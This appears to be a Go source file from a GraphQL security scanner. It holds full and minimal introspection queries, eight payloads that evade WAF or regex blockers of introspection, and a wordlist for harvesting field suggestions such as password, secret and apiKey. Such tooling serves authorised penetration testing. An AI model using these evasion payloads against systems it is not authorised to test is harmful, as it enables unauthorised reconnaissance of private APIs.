package introspection

// FullIntrospectionQuery is the comprehensive GraphQL introspection query (aligned with getschema.py)
const FullIntrospectionQuery = `
query IntrospectionQuery {
  __schema {
    queryType { name }
    mutationType { name }
    subscriptionType { name }
    types {
      ...FullType
    }
    directives {
      name
      description
      locations
      args {
        ...InputValue
      }
    }
  }
}

fragment FullType on __Type {
  kind
  name
  description
  fields(includeDeprecated: true) {
    name
    description
    args {
      ...InputValue
    }
    type {
      ...TypeRef
    }
    isDeprecated
    deprecationReason
  }
  inputFields {
    ...InputValue
  }
  interfaces {
    ...TypeRef
  }
  enumValues(includeDeprecated: true) {
    name
    description
    isDeprecated
    deprecationReason
  }
  possibleTypes {
    ...TypeRef
  }
}

fragment InputValue on __InputValue {
  name
  description
  type { ...TypeRef }
  defaultValue
}

fragment TypeRef on __Type {
  kind
  name
  ofType {
    kind
    name
    ofType {
      kind
      name
      ofType {
        kind
        name
        ofType {
          kind
          name
          ofType {
            kind
            name
          }
        }
      }
    }
  }
}
`

// MinimalIntrospectionQuery is a lightweight schema probe (from getschema.py --minimal)
const MinimalIntrospectionQuery = `{
  __schema {
    queryType { name }
    mutationType { name }
    subscriptionType { name }
    types {
      kind
      name
      fields(includeDeprecated: true) {
        name
        isDeprecated
        deprecationReason
        args {
          name
          type { kind name ofType { kind name ofType { kind name } } }
        }
        type { kind name ofType { kind name ofType { kind name } } }
      }
    }
  }
}`

// BypassAttempt defines a technique to bypass naive WAFs or regex-based introspection blockers
type BypassAttempt struct {
	Name      string
	Transport string // "POST_JSON", "GET", "POST_RAW", "POST_FORM"
	Query     string
	Variables map[string]interface{}
}

// IntrospectionBypassPayloads combines davidfortytwo/graphql-scanner bypasses + WAF regex evasion techniques
var IntrospectionBypassPayloads = []BypassAttempt{
	{
		Name:      "Alias-based __schema Bypass (s: __schema)",
		Transport: "POST_JSON",
		Query:     "query X { s: __schema { queryType { name } mutationType { name } types { kind name fields(includeDeprecated:true) { name args { name type { kind name ofType { kind name } } } type { kind name ofType { kind name } } } } } }",
	},
	{
		Name:      "Fragment Spread on __Schema Bypass",
		Transport: "POST_JSON",
		Query:     "fragment F on __Schema { queryType { name } mutationType { name } types { kind name fields { name type { kind name ofType { kind name } } } } } query { __schema { ...F } }",
	},
	{
		Name:      "@include(if: $x) Directive Variable Bypass",
		Transport: "POST_JSON",
		Query:     "query($x:Boolean!){ __schema @include(if:$x){ queryType { name } mutationType { name } types { kind name fields { name type { kind name ofType { kind name } } } } } }",
		Variables: map[string]interface{}{"x": true},
	},
	{
		Name:      "Newline & Tab Regex Evasion (__schema\\n\\t{)",
		Transport: "POST_JSON",
		Query:     "query{\n\t__schema\n\t{\n\t\tqueryType{name}\n\t\tmutationType{name}\n\t\ttypes{kind name fields{name args{name type{kind name}} type{kind name ofType{kind name}}}}\n\t}\n}",
	},
	{
		Name:      "Comma-Separated Whitespace Evasion",
		Transport: "POST_JSON",
		Query:     "query,{,__schema,{,queryType,{,name,},mutationType,{,name,},types,{,kind,name,fields,{,name,type,{,kind,name,},},},},}",
	},
	{
		Name:      "GET Query Parameter Introspection Bypass",
		Transport: "GET",
		Query:     MinimalIntrospectionQuery,
	},
	{
		Name:      "POST application/graphql Content-Type Bypass",
		Transport: "POST_RAW",
		Query:     MinimalIntrospectionQuery,
	},
	{
		Name:      "POST application/x-www-form-urlencoded Bypass",
		Transport: "POST_FORM",
		Query:     MinimalIntrospectionQuery,
	},
}

// CommonProbeWords are used to harvest "Did you mean..." field suggestions when introspection is disabled
var CommonProbeWords = []string{
	"user", "users", "me", "viewer", "account", "profile", "admin", "login",
	"auth", "token", "register", "password", "resetPassword", "updateUser",
	"createUser", "deleteUser", "order", "orders", "payment", "config",
	"settings", "search", "node", "nodes", "id", "email", "role", "permissions",
	"secret", "apiKey", "debug", "status", "health", "version", "organization",
}
